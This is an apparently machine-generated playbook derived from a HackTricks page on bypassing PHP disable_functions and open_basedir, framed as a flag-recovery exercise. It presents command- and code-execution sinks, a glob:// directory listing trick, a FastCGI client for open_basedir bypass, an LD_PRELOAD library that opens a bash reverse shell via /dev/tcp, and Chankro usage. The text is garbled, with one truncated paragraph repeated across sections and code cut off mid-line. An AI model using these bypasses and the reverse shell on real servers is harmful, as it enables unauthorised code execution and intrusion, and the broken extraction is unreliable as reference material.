# PHP - Useful Functions & disable\ functions/open\ basedir bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-65EDAADB37416043`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Note: A p0wny-shell php webshell can automatically check and bypass the following function if some of them be disabled. exec - Returns last line of commands output passthru - Passes commands output directly to the browser system - Passes commands output directly to the browser and returns last line shell\_exec - Returns commands output \\ (backticks) - Same as shell\_exec() popen - Opens read or write pipe to process of a command proc\_open - Similar to popen() but greater degree of control preg\_replace pcntl\_exec - Executes a program (by default in modern and not so modern PHP you need to load the pcntl.so module to use this function) mail / mb\_send\_mail - This function is used to send

## Concept

Note: A p0wny-shell php webshell can automatically check and bypass the following function if some of them be disabled. exec - Returns last line of commands output passthru - Passes commands output directly to the browser system - Passes commands output directly to the browser and returns last line shell\_exec - Returns commands output \\ (backticks) - Same as shell\_exec() popen - Opens read or write pipe to process of a command proc\_open - Similar to popen() but greater degree of control preg\_replace pcntl\_exec - Executes a program (by default in modern and not so modern PHP you need to load the pcntl.so module to use this function) mail / mb\_send\_mail - This function is used to send

## Objective

Reproduce the documented solution for PHP - Useful Functions & disable\ functions/open\ basedir bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PHP Command Execution
- PHP Command Execution (command 2)
- PHP Command Execution (command 3)
- PHP Code Execution

## Tools

curl, file, responder

## Phases

### analysis: PHP Command Execution

Note: A p0wny-shell php webshell can automatically check and bypass the following function if some of them be disabled. exec - Returns last line of commands output passthru - Passes commands output directly to the browser system - Passes commands output directly to the browser and returns last line shell\_exec - Returns commands output \\ (backticks) - Same as shell\_exec() popen - Opens read or write pipe to process of a command proc\_open - Similar to popen() but greater degree of control preg

```bash
echo exec("uname  -a");
```

**Expected:** output of the executed command, so it's recommended to create shell script that writes the output to a file, execute it using mail, and print the output: dl - This function can be used to dynamically load a PHP extension.

### analysis: PHP Command Execution (command 2)

Note: A p0wny-shell php webshell can automatically check and bypass the following function if some of them be disabled. exec - Returns last line of commands output passthru - Passes commands output directly to the browser system - Passes commands output directly to the browser and returns last line shell\_exec - Returns commands output \\ (backticks) - Same as shell\_exec() popen - Opens read or write pipe to process of a command proc\_open - Similar to popen() but greater degree of control preg

```bash
echo passthru("uname -a");
```

**Expected:** output of the executed command, so it's recommended to create shell script that writes the output to a file, execute it using mail, and print the output: dl - This function can be used to dynamically load a PHP extension.

### analysis: PHP Command Execution (command 3)

Note: A p0wny-shell php webshell can automatically check and bypass the following function if some of them be disabled. exec - Returns last line of commands output passthru - Passes commands output directly to the browser system - Passes commands output directly to the browser and returns last line shell\_exec - Returns commands output \\ (backticks) - Same as shell\_exec() popen - Opens read or write pipe to process of a command proc\_open - Similar to popen() but greater degree of control preg

```bash
echo system("uname -a");
```

**Expected:** output of the executed command, so it's recommended to create shell script that writes the output to a file, execute it using mail, and print the output: dl - This function can be used to dynamically load a PHP extension.

### analysis: PHP Code Execution

Apart from eval there are other ways to execute PHP code: include/require can be used for remote code execution in the form of Local File Include and Remote File Include vulnerabilities.

```php
${}              // If your input gets reflected in any PHP string, it will be executed.
eval()
assert()                   //  identical to eval()
preg_replace('/.*/e',...)  // e does an eval() on the match
create_function()          // Create a function and use eval()
include()
include_once()
require()
require_once()
$_GET['func_name']($_GET['argument']);

$func = new ReflectionFunction($_GET['func_name']);
$func->invoke();
// or
$func->invokeArgs(array());

// or serialize/unserialize function
```

### exploitation: Listing dirs with glob:// bypass

In this first example the glob:// protocol with some path bypass is used: Note1: In the path you can also use /e??/* to list /etc/* and any other folder.\ Note2: It looks like part of the code is duplicated, but that's actually necessary!\ Note3: This example is only useful to list folders not to read files

```php
__toString();
}
$it = new DirectoryIterator("glob:///v??/run/.*");
foreach($it as $f) {  
    $file_list[] = $f->__toString();
}
sort($file_list);  
foreach($file_list as $f){  
        echo "{$f}";
}
```

### exploitation: Full open\_basedir bypass abusing FastCGI

If you want to learn more about PHP-FPM and FastCGI you can read the first section of this page.\ If php-fpm is configured you can abuse it to completely bypass open\_basedir: Note that the first thing you need to do is find where is the unix socket of php-fpm. It use to be under /var/run so you can use the previous code to list the directory and find it.\ Code from here. This scripts will communicate with unix socket of php-fpm (usually located in /var/run if fpm is used) to execute arbitrary c

```php
* @version     1.0
 */
class FCGIClient
{
    const VERSION_1            = 1;
    const BEGIN_REQUEST        = 1;
    const ABORT_REQUEST        = 2;
    const END_REQUEST          = 3;
    const PARAMS               = 4;
    const STDIN                = 5;
    const STDOUT               = 6;
    const STDERR               = 7;
    const DATA                 = 8;
    const GET_VALUES           = 9;
    const GET_VALUES_RESULT    = 10;
    const UNKNOWN_TYPE         = 11;
    const MAXTYPE              = self::UNKNOWN_TYPE;
    const RESPONDER            = 1;
    const AUTHORIZER           = 2;
    const FILTER               = 3;
    const REQUEST_COMPLETE     = 0;
    const CANT_MPX_CONN        = 1;
    const OVERLOADED           = 2;
    const UNKNOWN_ROLE         = 3;
    const MAX_CONNS            = 'MAX_CONNS';
    const MAX_REQS             = 'MAX_REQS';
    const MPXS_CONNS           = 'MPXS_CONNS';
    const HEADER_LEN           = 8;
    /**
     * Socket
     * @var Resource
     */
    private $_sock = null;
    /**
     * Host
     * @var String
     */
    private $_host = null;
    /**
     * Port
     * @var Integer
     */
    private $_port = null;
    /**
     * Keep Alive
     * @var Boolean
     */
    private $_keepAlive = false;
    /**
     * Constructor
     *
     * @param String $host Host of the FastCGI application
     * @param Integer $port Port of the FastCGI application
     */
    public function __construct($host, $port = 9000) // and default value for port, just for unixdomain socket
    {
        $this->_host = $host;
        $this->_port = $port;
    }
    /**
     * Define whether or not the FastCGI application should keep the connection
     * alive at the end of a request
     *
     * @param Boolean $b true if the connection should stay alive, false otherwise
     */
    public function setKeepAlive($b)
    {
        $this->_keepAlive = (boolean)$b;
        if (!$this->_keepAlive && $this->_sock) {
            fclose($this->_sock);
        }
    }
    /**
     * Get the keep alive status
     *
     * @return Boolean true if the connection should stay alive, false otherwise
     */
    public function getKeepAlive()
    {
        return $this->_keepAlive;
    }
    /**
     * Create a connection to the FastCGI application
     */
    private function connect()
    {
        if (!$this->_sock) {
            //$this->_sock = fsockopen($this->_host, $this->_port, $errno, $errstr, 5);
            $this->_sock = stream_socket_client($this->_host, $errno, $errstr, 5);
            if (!$this->_sock) {
                throw new Exception('Unable to connect to FastCGI application');
            }
        }
    }
    /**
     * Build a FastCGI packet
     *
     * @param Integer $type Type of the packet
     * @param String $content Content of the packet
     * @param Integer $requestId RequestId
     */
    private function buildPacket($type, $content, $requestId = 1)
    {
        $clen = strlen($content);
        return chr(self::VERSION_1)         /* version */
            . chr($type)                    /* type */
            . chr(($requestId >> 8) & 0xFF) /* requestIdB1 */
            . chr($requestId & 0xFF)        /* requestIdB0 */
            . chr(($clen >> 8 ) & 0xFF)     /* contentLengthB1 */
            . chr($clen & 0xFF)             /* contentLengthB0 */
            . chr(0)                        /* paddingLength */
            . chr(0)                        /* reserved */
            . $content;                     /* content */
    }
    /**
     * Build an FastCGI Name value pair
     *
     * @param String $name Name
     * @param String $value Value
     * @return String FastCGI Name value pair
     */
    private function buildNvpair($name, $value)
    {
        $nlen = strlen($name);
        $vlen = strlen($value);
        if ($nlen > 24) | 0x80) . chr(($nlen >> 16) & 0xFF) . chr(($nlen >> 8) & 0xFF) . chr($nlen & 0xFF);
        }
        if ($vlen < 128) {
            /* valueLengthB0 */
            $nvpair .= chr($vlen);
```

### exploitation: Functions that can be used to bypass disable\_functions with LD\_PRELOAD

mail mb_send_mail: Effective when the php-mbstring module is installed. imap_mail: Works if php-imap module is present. libvirt_connect: Requires the php-libvirt-php module. gnupg_init: Utilizable with the php-gnupg module installed. new imagick(): This class can be abused to bypass restrictions. Detailed exploitation techniques can be found in a comprehensive writeup here. You can find here the fuzzing script that was used to find those functions. Here is a library you can compile to abuse the

```php
#include 
#include 
#include 
#include 

uid_t getuid(void){
	unsetenv("LD_PRELOAD");
	system("bash -c \"sh -i >& /dev/tcp/127.0.0.1/1234 0>&1\"");
	return 1;
}
```

### exploitation: Bypass using Chankro

In order to abuse this misconfiguration you can Chankro. This is a tool that will generate a PHP exploit that you need to upload to the vulnerable server and execute it (access it via web).\ Chankro will write inside the victims disc the library and the reverse shell you want to execute and will use the\*\*LD_PRELOAD trick + PHP mail()\*\* function to execute the reverse shell. Note that in order to use Chankro, mail and putenv cannot appear inside the disable_functions list.\ In the following e

```php
#!/bin/sh
whoami > /tmp/chankro_shell.out
```

### exploitation: Bypass using Chankro (command 2)

In order to abuse this misconfiguration you can Chankro. This is a tool that will generate a PHP exploit that you need to upload to the vulnerable server and execute it (access it via web).\ Chankro will write inside the victims disc the library and the reverse shell you want to execute and will use the\*\*LD_PRELOAD trick + PHP mail()\*\* function to execute the reverse shell. Note that in order to use Chankro, mail and putenv cannot appear inside the disable_functions list.\ In the following e

```bash
python2 chankro.py --arch 64 --input shell.sh --path /tmp --output bicho.php
```

### analysis: List of functions which accept callbacks

These functions accept a string parameter which could be used to call a function of the attacker's choice. Depending on the function the attacker may or may not have the ability to pass a parameter. In that case an Information Disclosure function like phpinfo() could be used. Callbacks / Callables Following lists from here

```php
// Function => Position of callback arguments
'ob_start' => 0,
'array_diff_uassoc' => -1,
'array_diff_ukey' => -1,
'array_filter' => 1,
'array_intersect_uassoc' => -1,
'array_intersect_ukey' => -1,
'array_map' => 0,
'array_reduce' => 1,
'array_udiff_assoc' => -1,
'array_udiff_uassoc' => array(-1, -2),
'array_udiff' => -1,
'array_uintersect_assoc' => -1,
'array_uintersect_uassoc' => array(-1, -2),
'array_uintersect' => -1,
'array_walk_recursive' => 1,
'array_walk' => 1,
'assert_options' => 1,
'uasort' => 1,
'uksort' => 1,
'usort' => 1,
'preg_replace_callback' => 1,
'spl_autoload_register' => 0,
'iterator_apply' => 1,
'call_user_func' => 0,
'call_user_func_array' => 0,
'register_shutdown_function' => 0,
'register_tick_function' => 0,
'set_error_handler' => 0,
'set_exception_handler' => 0,
'session_set_save_handler' => array(0, 1, 2, 3, 4, 5),
'sqlite_create_aggregate' => array(2, 3),
'sqlite_create_function' => 2,
```

### analysis: Information Disclosure

Most of these function calls are not sinks. But rather it maybe a vulnerability if any of the data returned is viewable to an attacker. If an attacker can see phpinfo() it is definitely a vulnerability.

```php
phpinfo
posix_mkfifo
posix_getlogin
posix_ttyname
getenv
get_current_user
proc_get_status
get_cfg_var
disk_free_space
disk_total_space
diskfreespace
getcwd
getlastmo
getmygid
getmyinode
getmypid
getmyuid
```

**Expected:** returned is viewable to an attacker.

### analysis: Filesystem Functions

According to RATS all filesystem functions in php are nasty. Some of these don't seem very useful to the attacker. Others are more useful than you might think. For instance if allow\_url\_fopen=On then a url can be used as a file path, so a call to copy($\_GET\['s'], $\_GET\['d']); can be used to upload a PHP script anywhere on the system. Also if a site is vulnerable to a request send via GET everyone of those file system functions can be abused to channel and attack to another host through you

```php
fopen
tmpfile
bzopen
gzopen
SplFileObject->__construct
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
